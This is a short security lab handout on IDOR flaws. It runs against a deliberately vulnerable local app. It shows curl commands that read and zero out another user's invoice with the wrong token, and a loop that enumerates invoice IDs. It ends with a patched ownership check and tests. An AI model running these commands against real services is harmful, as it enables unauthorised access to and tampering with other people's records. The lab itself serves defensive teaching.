# Lab 2.4 — IDOR (insecure direct object references)

1. `python vulnerable.py`
2. You're alex: `curl -H 'Authorization: Bearer tok-alex' http://127.0.0.1:5000/api/invoices/101`
3. Change 101 to 102. That's sam's invoice. Then edit it:
   `curl -X PATCH -H 'Authorization: Bearer tok-alex' -H 'Content-Type: application/json' -d '{"amount":0}' http://127.0.0.1:5000/api/invoices/102`
4. Enumerate: `for i in $(seq 95 110); do curl -s -o /dev/null -w "$i %{http_code}\n" -H 'Authorization: Bearer tok-alex' http://127.0.0.1:5000/api/invoices/$i; done`
   (In Burp: send to Intruder, mark the ID, numbers payload.)
5. Read `owned()` in `patched.py`, then `pytest -v`.

**Takeaway:** being logged in isn't permission. Check "does *this* user own *this* object?" on every request.
